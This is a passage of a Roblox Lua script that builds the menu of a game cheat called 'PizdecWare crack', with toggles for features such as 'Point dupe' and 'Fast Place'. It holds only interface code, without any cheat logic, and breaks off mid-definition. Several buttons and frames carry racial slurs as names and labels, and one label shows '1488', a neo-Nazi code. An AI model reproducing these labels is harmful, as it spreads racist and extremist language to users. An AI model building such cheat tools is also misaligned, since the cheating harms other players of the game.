local Player = game:GetService("Players").LocalPlayer

local ScreenGui = Instance.new("ScreenGui")

-- Функция для обработки нажатия кнопок
local function setupButton(button)
    local isMoved = false
    local originalPosition = button.Position
    
    button.MouseButton1Click:Connect(function()
        if not isMoved then
            -- Двигаем вправо и меняем цвет на темно-фиолетовый
            button.Position = UDim2.new(
                originalPosition.X.Scale,
                originalPosition.X.Offset + 20,
                originalPosition.Y.Scale,
                originalPosition.Y.Offset
            )
            button.BackgroundColor3 = Color3.fromRGB(85, 0, 127) -- Темно-фиолетовый
            isMoved = true
        else
            -- Возвращаем обратно и меняем цвет на 68, 68, 68
            button.Position = originalPosition
            button.BackgroundColor3 = Color3.fromRGB(68, 68, 68)
            isMoved = false
        end
    end)
end

local Frame = Instance.new("Frame")
Frame.Size = UDim2.new(0, 485, 0, 351)
Frame.Position = UDim2.new(0.35945481061935425, 0, 0.3201219439506531, 0)
Frame.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
Frame.BorderColor3 = Color3.fromRGB(0, 0, 0)
Frame.BorderSizePixel = 0
Frame.AnchorPoint = Vector2.new(0, 0)

    local Frame_2 = Instance.new("Frame")
    Frame_2.Size = UDim2.new(0, 107, 0, 379)
    Frame_2.Position = UDim2.new(-0.2032054215669632, 0, -0.08116927742958069, 0)
    Frame_2.BackgroundColor3 = Color3.fromRGB(68, 68, 68)
    Frame_2.BorderColor3 = Color3.fromRGB(0, 0, 0)
    Frame_2.BorderSizePixel = 0
    Frame_2.AnchorPoint = Vector2.new(0, 0)

        local TextLabel = Instance.new("TextLabel")
        TextLabel.Size = UDim2.new(0, 200, 0, 60)
        TextLabel.Position = UDim2.new(-0.7884658575057983, 0, 0.02025974728167057, 0)
        TextLabel.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel.BackgroundTransparency = 1
        TextLabel.BorderColor3 = Color3.fromRGB(54, 54, 54)
        TextLabel.BorderSizePixel = 0
        TextLabel.Text = "Main"
        TextLabel.TextColor3 = Color3.fromRGB(0, 0, 0)
        TextLabel.TextSize = 14
        TextLabel.Font = Enum.Font.FredokaOne
        TextLabel.AnchorPoint = Vector2.new(0, 0)
        TextLabel.Parent = Frame_2

        local TextButton = Instance.new("TextButton")
        TextButton.Size = UDim2.new(0, 89, 0, 41)
        TextButton.Position = UDim2.new(0.08411215245723724, 0, 0.16635502874851227, 0)
        TextButton.BackgroundColor3 = Color3.fromRGB(170, 0, 255)
        TextButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
        TextButton.BorderSizePixel = 0
        TextButton.Text = "Misc"
        TextButton.TextColor3 = Color3.fromRGB(0, 0, 0)
        TextButton.TextSize = 25
        TextButton.Font = Enum.Font.FredokaOne
        TextButton.AnchorPoint = Vector2.new(0, 0)

            local UICorner = Instance.new("UICorner")
            UICorner.Parent = TextButton
        TextButton.Parent = Frame_2

        local Frame_3 = Instance.new("Frame")
        Frame_3.Size = UDim2.new(0, 582, 0, 1)
        Frame_3.Position = UDim2.new(-2.852110014828213e-07, 0, 0.07928377389907837, 0)
        Frame_3.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        Frame_3.BorderColor3 = Color3.fromRGB(0, 0, 0)
        Frame_3.BorderSizePixel = 0
        Frame_3.AnchorPoint = Vector2.new(0, 0)
        Frame_3.Parent = Frame_2

        local Frame_4 = Instance.new("Frame")
        Frame_4.Size = UDim2.new(0, 1, 0, 349)
        Frame_4.Position = UDim2.new(0.986491858959198, 0, 0.07427055388689041, 0)
        Frame_4.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        Frame_4.BorderColor3 = Color3.fromRGB(0, 0, 0)
        Frame_4.BorderSizePixel = 0
        Frame_4.AnchorPoint = Vector2.new(0, 0)
        Frame_4.Parent = Frame_2
    Frame_2.Parent = Frame

    local Frame_5 = Instance.new("Frame")
    Frame_5.Size = UDim2.new(0, 107, 0, 18)
    Frame_5.Position = UDim2.new(-0.2032054215669632, 0, -0.0811692401766777, 0)
    Frame_5.BackgroundColor3 = Color3.fromRGB(68, 68, 68)
    Frame_5.BorderColor3 = Color3.fromRGB(0, 0, 0)
    Frame_5.BorderSizePixel = 0
    Frame_5.AnchorPoint = Vector2.new(0, 0)

        local TextLabel_2 = Instance.new("TextLabel")
        TextLabel_2.Size = UDim2.new(0, 86, 0, 34)
        TextLabel_2.Position = UDim2.new(0.08411215245723724, 0, -0.05555301159620285, 0)
        TextLabel_2.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_2.BackgroundTransparency = 1
        TextLabel_2.BorderColor3 = Color3.fromRGB(0, 0, 0)
        TextLabel_2.BorderSizePixel = 0
        TextLabel_2.Text = "PizdecWare crack"
        TextLabel_2.TextColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_2.TextSize = 14
        TextLabel_2.Font = Enum.Font.FredokaOne
        TextLabel_2.AnchorPoint = Vector2.new(0, 0)
        TextLabel_2.Parent = Frame_5
    Frame_5.Parent = Frame

    local Frame_6 = Instance.new("Frame")
    Frame_6.Size = UDim2.new(0, 476, 0, 29)
    Frame_6.Position = UDim2.new(0.01741301454603672, 0, -0.08116936683654785, 0)
    Frame_6.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
    Frame_6.BorderColor3 = Color3.fromRGB(0, 0, 0)
    Frame_6.BorderSizePixel = 0
    Frame_6.AnchorPoint = Vector2.new(0, 0)

        local TextLabel_3 = Instance.new("TextLabel")
        TextLabel_3.Size = UDim2.new(0, 62, 0, 50)
        TextLabel_3.Position = UDim2.new(-0.004201680887490511, 0, -0.37931033968925476, 0)
        TextLabel_3.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_3.BackgroundTransparency = 1
        TextLabel_3.BorderColor3 = Color3.fromRGB(0, 0, 0)
        TextLabel_3.BorderSizePixel = 0
        TextLabel_3.Text = "Misc"
        TextLabel_3.TextColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_3.TextSize = 17
        TextLabel_3.Font = Enum.Font.FredokaOne
        TextLabel_3.AnchorPoint = Vector2.new(0, 0)
        TextLabel_3.Parent = Frame_6
    Frame_6.Parent = Frame

    local Others = Instance.new("Frame")
    Others.Name = "Others"
    Others.Size = UDim2.new(0, 239, 0, 28)
    Others.Position = UDim2.new(0.04241503030061722, 0, 0.04446350410580635, 0)
    Others.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
    Others.BorderColor3 = Color3.fromRGB(0, 0, 0)
    Others.AnchorPoint = Vector2.new(0, 0)

        local UICorner_2 = Instance.new("UICorner")
        UICorner_2.Parent = Others

        local TextLabel_4 = Instance.new("TextLabel")
        TextLabel_4.Size = UDim2.new(0, 78, 0, 50)
        TextLabel_4.Position = UDim2.new(-0.04964660853147507, 0, -0.4087306559085846, 0)
        TextLabel_4.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_4.BackgroundTransparency = 1
        TextLabel_4.BorderColor3 = Color3.fromRGB(0, 0, 0)
        TextLabel_4.BorderSizePixel = 0
        TextLabel_4.Text = "Others"
        TextLabel_4.TextColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_4.TextSize = 17
        TextLabel_4.Font = Enum.Font.FredokaOne
        TextLabel_4.AnchorPoint = Vector2.new(0, 0)
        TextLabel_4.Parent = Others

        local Frame_7 = Instance.new("Frame")
        Frame_7.Size = UDim2.new(0, 200, 0, 7)
        Frame_7.Position = UDim2.new(0, 0, 0.740740180015564, 0)
        Frame_7.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        Frame_7.BorderColor3 = Color3.fromRGB(30, 30, 30)
        Frame_7.BorderSizePixel = 0
        Frame_7.AnchorPoint = Vector2.new(0, 0)
        Frame_7.Parent = Others

        local Frame_8 = Instance.new("Frame")
        Frame_8.Size = UDim2.new(0, 241, 0, 45)
        Frame_8.Position = UDim2.new(0, 0, 4.444443702697754, 0)
        Frame_8.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        Frame_8.BorderColor3 = Color3.fromRGB(60, 60, 60)
        Frame_8.BorderSizePixel = 0
        Frame_8.AnchorPoint = Vector2.new(0, 0)

            local UICorner_3 = Instance.new("UICorner")
            UICorner_3.Parent = Frame_8
        Frame_8.Parent = Others

        local Frame_9 = Instance.new("Frame")
        Frame_9.Size = UDim2.new(0, 238, 0, 1)
        Frame_9.Position = UDim2.new(0, 0, 0.999999463558197, 0)
        Frame_9.BackgroundColor3 = Color3.fromRGB(73, 73, 73)
        Frame_9.BorderColor3 = Color3.fromRGB(60, 60, 60)
        Frame_9.AnchorPoint = Vector2.new(0, 0)
        Frame_9.Parent = Others

        local Frame_10 = Instance.new("Frame")
        Frame_10.Size = UDim2.new(0, 241, 0, 100)
        Frame_10.Position = UDim2.new(0, 0, 0.999999463558197, 0)
        Frame_10.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        Frame_10.BorderColor3 = Color3.fromRGB(60, 60, 60)
        Frame_10.BorderSizePixel = 0
        Frame_10.AnchorPoint = Vector2.new(0, 0)
        Frame_10.Parent = Others

        local Frame_11 = Instance.new("Frame")
        Frame_11.Size = UDim2.new(0, 50, 0, 22)
        Frame_11.Position = UDim2.new(0.6823068261146545, 0, 1.4074068069458008, 0)
        Frame_11.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
        Frame_11.BorderColor3 = Color3.fromRGB(0, 0, 0)
        Frame_11.BorderSizePixel = 0
        Frame_11.AnchorPoint = Vector2.new(0, 0)

            local Button1 = Instance.new("TextButton")
            Button1.Name = "Button1"
            Button1.Size = UDim2.new(0, 18, 0, 17)
            Button1.Position = UDim2.new(0.1215057373046875, 0, 0.12289498001337051, 0)
            Button1.BackgroundColor3 = Color3.fromRGB(68, 68, 68)
            Button1.BorderColor3 = Color3.fromRGB(0, 0, 0)
            Button1.BorderSizePixel = 0
            Button1.Text = ""
            Button1.TextColor3 = Color3.fromRGB(0, 0, 0)
            Button1.TextSize = 14
            Button1.Font = Enum.Font.SourceSans
            Button1.AnchorPoint = Vector2.new(0, 0)

                local UICorner_4 = Instance.new("UICorner")
                UICorner_4.Parent = Button1
            Button1.Parent = Frame_11

            local TextLabel_5 = Instance.new("TextLabel")
            TextLabel_5.Size = UDim2.new(0, 200, 0, 50)
            TextLabel_5.Position = UDim2.new(-4.129193305969238, 0, -0.6447809338569641, 0)
            TextLabel_5.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
            TextLabel_5.BackgroundTransparency = 1
            TextLabel_5.BorderColor3 = Color3.fromRGB(0, 0, 0)
            TextLabel_5.BorderSizePixel = 0
            TextLabel_5.Text = "Point dupe"
            TextLabel_5.TextColor3 = Color3.fromRGB(255, 255, 255)
            TextLabel_5.TextSize = 20
            TextLabel_5.Font = Enum.Font.FredokaOne
            TextLabel_5.AnchorPoint = Vector2.new(0, 0)
            TextLabel_5.Parent = Frame_11

            local UICorner_5 = Instance.new("UICorner")
            UICorner_5.Parent = Frame_11
        Frame_11.Parent = Others

        local Frame_12 = Instance.new("Frame")
        Frame_12.Size = UDim2.new(0, 50, 0, 23)
        Frame_12.Position = UDim2.new(0.678192138671875, 0, 3.1946699619293213, 0)
        Frame_12.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
        Frame_12.BorderColor3 = Color3.fromRGB(0, 0, 0)
        Frame_12.BorderSizePixel = 0
        Frame_12.AnchorPoint = Vector2.new(0, 0)

            local Button2 = Instance.new("TextButton")
            Button2.Name = "Button2"
            Button2.Size = UDim2.new(0, 18, 0, 17)
            Button2.Position = UDim2.new(0.11999999731779099, 0, 0.14166641235351562, 0)
            Button2.BackgroundColor3 = Color3.fromRGB(68, 68, 68)
            Button2.BorderColor3 = Color3.fromRGB(0, 0, 0)
            Button2.BorderSizePixel = 0
            Button2.Text = ""
            Button2.TextColor3 = Color3.fromRGB(0, 0, 0)
            Button2.TextSize = 14
            Button2.Font = Enum.Font.SourceSans
            Button2.AnchorPoint = Vector2.new(0, 0)

                local UICorner_6 = Instance.new("UICorner")
                UICorner_6.Parent = Button2
            Button2.Parent = Frame_12

            local TextLabel_6 = Instance.new("TextLabel")
            TextLabel_6.Size = UDim2.new(0, 100, 0, 50)
            TextLabel_6.Position = UDim2.new(-2.5999999046325684, 0, -0.695652186870575, 0)
            TextLabel_6.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
            TextLabel_6.BackgroundTransparency = 1
            TextLabel_6.BorderColor3 = Color3.fromRGB(0, 0, 0)
            TextLabel_6.BorderSizePixel = 0
            TextLabel_6.Text = "Remove Nigga cum"
            TextLabel_6.TextColor3 = Color3.fromRGB(255, 255, 255)
            TextLabel_6.TextSize = 20
            TextLabel_6.Font = Enum.Font.FredokaOne
            TextLabel_6.AnchorPoint = Vector2.new(0, 0)
            TextLabel_6.Parent = Frame_12

            local UICorner_7 = Instance.new("UICorner")
            UICorner_7.Parent = Frame_12
        Frame_12.Parent = Others

        local Inf_Niggas = Instance.new("TextButton")
        Inf_Niggas.Name = "Inf Niggas"
        Inf_Niggas.Size = UDim2.new(0, 93, 0, 29)
        Inf_Niggas.Position = UDim2.new(0.03827185183763504, 0, 4.559088706970215, 0)
        Inf_Niggas.BackgroundColor3 = Color3.fromRGB(170, 0, 255)
        Inf_Niggas.BorderColor3 = Color3.fromRGB(0, 0, 0)
        Inf_Niggas.BorderSizePixel = 0
        Inf_Niggas.Text = "Inf Niggas"
        Inf_Niggas.TextColor3 = Color3.fromRGB(255, 255, 255)
        Inf_Niggas.TextSize = 14
        Inf_Niggas.Font = Enum.Font.FredokaOne
        Inf_Niggas.AnchorPoint = Vector2.new(0, 0)

            local UICorner_8 = Instance.new("UICorner")
            UICorner_8.Parent = Inf_Niggas
        Inf_Niggas.Parent = Others

        local Nigga_Balls = Instance.new("TextButton")
        Nigga_Balls.Name = "Nigga Balls"
        Nigga_Balls.Size = UDim2.new(0, 93, 0, 29)
        Nigga_Balls.Position = UDim2.new(0.5491202473640442, 0, 4.559088706970215, 0)
        Nigga_Balls.BackgroundColor3 = Color3.fromRGB(170, 0, 255)
        Nigga_Balls.BorderColor3 = Color3.fromRGB(0, 0, 0)
        Nigga_Balls.BorderSizePixel = 0
        Nigga_Balls.Text = "Nigga Balls"
        Nigga_Balls.TextColor3 = Color3.fromRGB(255, 255, 255)
        Nigga_Balls.TextSize = 14
        Nigga_Balls.Font = Enum.Font.FredokaOne
        Nigga_Balls.AnchorPoint = Vector2.new(0, 0)

            local UICorner_9 = Instance.new("UICorner")
            UICorner_9.Parent = Nigga_Balls
        Nigga_Balls.Parent = Others
    Others.Parent = Frame

    local Fast_Place = Instance.new("Frame")
    Fast_Place.Name = "Fast Place"
    Fast_Place.Size = UDim2.new(0, 200, 0, 27)
    Fast_Place.Position = UDim2.new(0.5708708763122559, 0, 0.04900636151432991, 0)
    Fast_Place.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
    Fast_Place.BorderColor3 = Color3.fromRGB(0, 0, 0)
    Fast_Place.AnchorPoint = Vector2.new(0, 0)

        local TextLabel_7 = Instance.new("TextLabel")
        TextLabel_7.Size = UDim2.new(0, 200, 0, 50)
        TextLabel_7.Position = UDim2.new(-0.2837490737438202, 0, -0.44444501399993896, 0)
        TextLabel_7.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_7.BackgroundTransparency = 1
        TextLabel_7.BorderColor3 = Color3.fromRGB(0, 0, 0)
        TextLabel_7.BorderSizePixel = 0
        TextLabel_7.Text = "Fast Place"
        TextLabel_7.TextColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_7.TextSize = 17
        TextLabel_7.Font = Enum.Font.FredokaOne
        TextLabel_7.AnchorPoint = Vector2.new(0, 0)
        TextLabel_7.Parent = Fast_Place

        local Frame_13 = Instance.new("Frame")
        Frame_13.Size = UDim2.new(0, 200, 0, 7)
        Frame_13.Position = UDim2.new(0, 0, 0.740740180015564, 0)
        Frame_13.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        Frame_13.BorderColor3 = Color3.fromRGB(30, 30, 30)
        Frame_13.BorderSizePixel = 0
        Frame_13.AnchorPoint = Vector2.new(0, 0)
        Frame_13.Parent = Fast_Place

        local Frame_14 = Instance.new("Frame")
        Frame_14.Size = UDim2.new(0, 199, 0, 18)
        Frame_14.Position = UDim2.new(0, 0, 4.444443702697754, 0)
        Frame_14.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        Frame_14.BorderColor3 = Color3.fromRGB(60, 60, 60)
        Frame_14.BorderSizePixel = 0
        Frame_14.AnchorPoint = Vector2.new(0, 0)

            local UICorner_10 = Instance.new("UICorner")
            UICorner_10.Parent = Frame_14
        Frame_14.Parent = Fast_Place

        local Frame_15 = Instance.new("Frame")
        Frame_15.Size = UDim2.new(0, 199, 0, 1)
        Frame_15.Position = UDim2.new(0, 0, 0.999999463558197, 0)
        Frame_15.BackgroundColor3 = Color3.fromRGB(73, 73, 73)
        Frame_15.BorderColor3 = Color3.fromRGB(60, 60, 60)
        Frame_15.AnchorPoint = Vector2.new(0, 0)
        Frame_15.Parent = Fast_Place

        local Frame_16 = Instance.new("Frame")
        Frame_16.Size = UDim2.new(0, 199, 0, 100)
        Frame_16.Position = UDim2.new(0, 0, 1, 0)
        Frame_16.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        Frame_16.BorderColor3 = Color3.fromRGB(60, 60, 60)
        Frame_16.BorderSizePixel = 0
        Frame_16.AnchorPoint = Vector2.new(0, 0)
        Frame_16.Parent = Fast_Place

        local Frame_17 = Instance.new("Frame")
        Frame_17.Size = UDim2.new(0, 50, 0, 22)
        Frame_17.Position = UDim2.new(0.6823068261146545, 0, 1.4074068069458008, 0)
        Frame_17.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
        Frame_17.BorderColor3 = Color3.fromRGB(0, 0, 0)
        Frame_17.BorderSizePixel = 0
        Frame_17.AnchorPoint = Vector2.new(0, 0)

            local Button3 = Instance.new("TextButton")
            Button3.Name = "Button3"
            Button3.Size = UDim2.new(0, 18, 0, 17)
            Button3.Position = UDim2.new(0.1215057373046875, 0, 0.12289498001337051, 0)
            Button3.BackgroundColor3 = Color3.fromRGB(68, 68, 68)
            Button3.BorderColor3 = Color3.fromRGB(0, 0, 0)
            Button3.BorderSizePixel = 0
            Button3.Text = ""
            Button3.TextColor3 = Color3.fromRGB(0, 0, 0)
            Button3.TextSize = 14
            Button3.Font = Enum.Font.SourceSans
            Button3.AnchorPoint = Vector2.new(0, 0)

                local UICorner_11 = Instance.new("UICorner")
                UICorner_11.Parent = Button3
            Button3.Parent = Frame_17

            local TextLabel_8 = Instance.new("TextLabel")
            TextLabel_8.Size = UDim2.new(0, 200, 0, 50)
            TextLabel_8.Position = UDim2.new(-3.889193058013916, 0, -0.6447809338569641, 0)
            TextLabel_8.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
            TextLabel_8.BackgroundTransparency = 1
            TextLabel_8.BorderColor3 = Color3.fromRGB(0, 0, 0)
            TextLabel_8.BorderSizePixel = 0
            TextLabel_8.Text = "Enable"
            TextLabel_8.TextColor3 = Color3.fromRGB(255, 255, 255)
            TextLabel_8.TextSize = 20
            TextLabel_8.Font = Enum.Font.FredokaOne
            TextLabel_8.AnchorPoint = Vector2.new(0, 0)
            TextLabel_8.Parent = Frame_17

            local UICorner_12 = Instance.new("UICorner")
            UICorner_12.Parent = Frame_17
        Frame_17.Parent = Fast_Place

        local UICorner_13 = Instance.new("UICorner")
        UICorner_13.Parent = Fast_Place

        local Frame_18 = Instance.new("Frame")
        Frame_18.Size = UDim2.new(0, 50, 0, 23)
        Frame_18.Position = UDim2.new(0.678192138671875, 0, 3.1946699619293213, 0)
        Frame_18.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
        Frame_18.BorderColor3 = Color3.fromRGB(0, 0, 0)
        Frame_18.BorderSizePixel = 0
        Frame_18.AnchorPoint = Vector2.new(0, 0)

            local Button4 = Instance.new("TextButton")
            Button4.Name = "Button4"
            Button4.Size = UDim2.new(0, 18, 0, 17)
            Button4.Position = UDim2.new(0.11999999731779099, 0, 0.14166641235351562, 0)
            Button4.BackgroundColor3 = Color3.fromRGB(68, 68, 68)
            Button4.BorderColor3 = Color3.fromRGB(0, 0, 0)
            Button4.BorderSizePixel = 0
            Button4.Text = ""
            Button4.TextColor3 = Color3.fromRGB(0, 0, 0)
            Button4.TextSize = 14
            Button4.Font = Enum.Font.SourceSans
            Button4.AnchorPoint = Vector2.new(0, 0)

                local UICorner_14 = Instance.new("UICorner")
                UICorner_14.Parent = Button4
            Button4.Parent = Frame_18

            local TextLabel_9 = Instance.new("TextLabel")
            TextLabel_9.Size = UDim2.new(0, 100, 0, 50)
            TextLabel_9.Position = UDim2.new(-2.9000000953674316, 0, -0.6086956262588501, 0)
            TextLabel_9.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
            TextLabel_9.BackgroundTransparency = 1
            TextLabel_9.BorderColor3 = Color3.fromRGB(0, 0, 0)
            TextLabel_9.BorderSizePixel = 0
            TextLabel_9.Text = "Zacep"
            TextLabel_9.TextColor3 = Color3.fromRGB(255, 255, 255)
            TextLabel_9.TextSize = 20
            TextLabel_9.Font = Enum.Font.FredokaOne
            TextLabel_9.AnchorPoint = Vector2.new(0, 0)
            TextLabel_9.Parent = Frame_18

            local UICorner_15 = Instance.new("UICorner")
            UICorner_15.Parent = Frame_18
        Frame_18.Parent = Fast_Place
    Fast_Place.Parent = Frame

    local ZOV_Niggas = Instance.new("Frame")
    ZOV_Niggas.Name = "ZOV Niggas"
    ZOV_Niggas.Size = UDim2.new(0, 239, 0, 28)
    ZOV_Niggas.Position = UDim2.new(0.04241503030061722, 0, 0.5566239356994629, 0)
    ZOV_Niggas.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
    ZOV_Niggas.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ZOV_Niggas.AnchorPoint = Vector2.new(0, 0)

        local TextLabel_10 = Instance.new("TextLabel")
        TextLabel_10.Size = UDim2.new(0, 200, 0, 50)
        TextLabel_10.Position = UDim2.new(-0.2965085506439209, 0, -0.4444449245929718, 0)
        TextLabel_10.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_10.BackgroundTransparency = 1
        TextLabel_10.BorderColor3 = Color3.fromRGB(0, 0, 0)
        TextLabel_10.BorderSizePixel = 0
        TextLabel_10.Text = "Others"
        TextLabel_10.TextColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_10.TextSize = 17
        TextLabel_10.Font = Enum.Font.FredokaOne
        TextLabel_10.AnchorPoint = Vector2.new(0, 0)
        TextLabel_10.Parent = ZOV_Niggas

        local Frame_19 = Instance.new("Frame")
        Frame_19.Size = UDim2.new(0, 200, 0, 7)
        Frame_19.Position = UDim2.new(0, 0, 0.740740180015564, 0)
        Frame_19.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        Frame_19.BorderColor3 = Color3.fromRGB(30, 30, 30)
        Frame_19.BorderSizePixel = 0
        Frame_19.AnchorPoint = Vector2.new(0, 0)
        Frame_19.Parent = ZOV_Niggas

        local Frame_20 = Instance.new("Frame")
        Frame_20.Size = UDim2.new(0, 241, 0, 23)
        Frame_20.Position = UDim2.new(0, 0, 4.4444451332092285, 0)
        Frame_20.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        Frame_20.BorderColor3 = Color3.fromRGB(60, 60, 60)
        Frame_20.BorderSizePixel = 0
        Frame_20.AnchorPoint = Vector2.new(0, 0)

            local UICorner_16 = Instance.new("UICorner")
            UICorner_16.Parent = Frame_20
        Frame_20.Parent = ZOV_Niggas

        local Frame_21 = Instance.new("Frame")
        Frame_21.Size = UDim2.new(0, 238, 0, 1)
        Frame_21.Position = UDim2.new(0, 0, 0.999999463558197, 0)
        Frame_21.BackgroundColor3 = Color3.fromRGB(73, 73, 73)
        Frame_21.BorderColor3 = Color3.fromRGB(60, 60, 60)
        Frame_21.AnchorPoint = Vector2.new(0, 0)
        Frame_21.Parent = ZOV_Niggas

        local Frame_22 = Instance.new("Frame")
        Frame_22.Size = UDim2.new(0, 241, 0, 100)
        Frame_22.Position = UDim2.new(0, 0, 0.999999463558197, 0)
        Frame_22.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
        Frame_22.BorderColor3 = Color3.fromRGB(60, 60, 60)
        Frame_22.BorderSizePixel = 0
        Frame_22.AnchorPoint = Vector2.new(0, 0)
        Frame_22.Parent = ZOV_Niggas

        local Frame_23 = Instance.new("Frame")
        Frame_23.Size = UDim2.new(0, 50, 0, 23)
        Frame_23.Position = UDim2.new(0.6823760867118835, 0, 2.6589550971984863, 0)
        Frame_23.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
        Frame_23.BorderColor3 = Color3.fromRGB(0, 0, 0)
        Frame_23.BorderSizePixel = 0
        Frame_23.AnchorPoint = Vector2.new(0, 0)

            local Button5 = Instance.new("TextButton")
            Button5.Name = "Button5"
            Button5.Size = UDim2.new(0, 18, 0, 17)
            Button5.Position = UDim2.new(0.11999999731779099, 0, 0.14166641235351562, 0)
            Button5.BackgroundColor3 = Color3.fromRGB(68, 68, 68)
            Button5.BorderColor3 = Color3.fromRGB(0, 0, 0)
            Button5.BorderSizePixel = 0
            Button5.Text = ""
            Button5.TextColor3 = Color3.fromRGB(0, 0, 0)
            Button5.TextSize = 14
            Button5.Font = Enum.Font.SourceSans
            Button5.AnchorPoint = Vector2.new(0, 0)

                local UICorner_17 = Instance.new("UICorner")
                UICorner_17.Parent = Button5
            Button5.Parent = Frame_23

            local TextLabel_11 = Instance.new("TextLabel")
            TextLabel_11.Size = UDim2.new(0, 100, 0, 50)
            TextLabel_11.Position = UDim2.new(-3.2799999713897705, 0, -0.6086956262588501, 0)
            TextLabel_11.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
            TextLabel_11.BackgroundTransparency = 1
            TextLabel_11.BorderColor3 = Color3.fromRGB(0, 0, 0)
            TextLabel_11.BorderSizePixel = 0
            TextLabel_11.Text = "Visible"
            TextLabel_11.TextColor3 = Color3.fromRGB(255, 255, 255)
            TextLabel_11.TextSize = 20
            TextLabel_11.Font = Enum.Font.FredokaOne
            TextLabel_11.AnchorPoint = Vector2.new(0, 0)
            TextLabel_11.Parent = Frame_23

            local Frame_24 = Instance.new("Frame")
            Frame_24.Size = UDim2.new(0, 216, 0, 3)
            Frame_24.Position = UDim2.new(-3.0823426246643066, 0, -0.36278367042541504, 0)
            Frame_24.BackgroundColor3 = Color3.fromRGB(170, 0, 255)
            Frame_24.BorderColor3 = Color3.fromRGB(0, 0, 0)
            Frame_24.BorderSizePixel = 0
            Frame_24.AnchorPoint = Vector2.new(0, 0)

                local Frame_25 = Instance.new("Frame")
                Frame_25.Size = UDim2.new(0, 18, 0, 17)
                Frame_25.Position = UDim2.new(0.9814814925193787, 0, -2.3333332538604736, 0)
                Frame_25.BackgroundColor3 = Color3.fromRGB(170, 0, 255)
                Frame_25.BorderColor3 = Color3.fromRGB(0, 0, 0)
                Frame_25.BorderSizePixel = 0
                Frame_25.AnchorPoint = Vector2.new(0, 0)

                    local UICorner_18 = Instance.new("UICorner")
                    UICorner_18.Parent = Frame_25
                Frame_25.Parent = Frame_24

                local TextLabel_12 = Instance.new("TextLabel")
                TextLabel_12.Size = UDim2.new(0, 99, 0, 50)
                TextLabel_12.Position = UDim2.new(0.7083333134651184, 0, -15.333333015441895, 0)
                TextLabel_12.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                TextLabel_12.BackgroundTransparency = 1
                TextLabel_12.BorderColor3 = Color3.fromRGB(0, 0, 0)
                TextLabel_12.BorderSizePixel = 0
                TextLabel_12.Text = "1488"
                TextLabel_12.TextColor3 = Color3.fromRGB(255, 255, 255)
                TextLabel_12.TextSize = 18
                TextLabel_12.Font = Enum.Font.FredokaOne
                TextLabel_12.AnchorPoint = Vector2.new(0, 0)
                TextLabel_12.Parent = Frame_24
            Frame_24.Parent = Frame_23

            local UICorner_19 = Instance.new("UICorner")
            UICorner_19.Parent = Frame_23
        Frame_23.Parent = ZOV_Niggas

        local Reset = Instance.new("TextButton")
        Reset.Name = "Reset"
        Reset.Size = UDim2.new(0, 93, 0, 29)
        Reset.Position = UDim2.new(0.04245595261454582, 0, 3.916231393814087, 0)
        Reset.BackgroundColor3 = Color3.fromRGB(170, 0, 255)
        Reset.BorderColor3 = Color3.fromRGB(0, 0, 0)
        Reset.BorderSizePixel = 0
        Reset.Text = "Reset"
        Reset.TextColor3 = Color3.fromRGB(255, 255, 255)
        Reset.TextSize = 14
        Reset.Font = Enum.Font.FredokaOne
        Reset.AnchorPoint = Vector2.new(0, 0)

            local UICorner_20 = Instance.new("UICorner")
            UICorner_20.Parent = Reset
        Reset.Parent = ZOV_Niggas

        local Connect = Instance.new("TextButton")
        Connect.Name = "Connect"
        Connect.Size = UDim2.new(0, 93, 0, 29)
        Connect.Position = UDim2.new(0.5529162287712097, 0, 3.916231393814087, 0)
        Connect.BackgroundColor3 = Color3.fromRGB(170, 0, 255)
        Connect.BorderColor3 = Color3.fromRGB(0, 0, 0)
        Connect.BorderSizePixel = 0
        Connect.Text = "Connect"
        Connect.TextColor3 = Color3.fromRGB(255, 255, 255)
        Connect.TextSize = 14
        Connect.Font = Enum.Font.FredokaOne
        Connect.AnchorPoint = Vector2.new(0, 0)

            local UICorner_21 = Instance.new("UICorner")
            UICorner_21.Parent = Connect
        Connect.Parent = ZOV_Niggas

        local TextLabel_13 = Instance.new("TextLabel")
        TextLabel_13.Size = UDim2.new(0, 73, 0, 50)
        TextLabel_13.Position = UDim2.new(0.03765690326690674, 0, 0.7142857313156128, 0)
        TextLabel_13.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
        TextLabel_13.BackgroundTransparency = 1
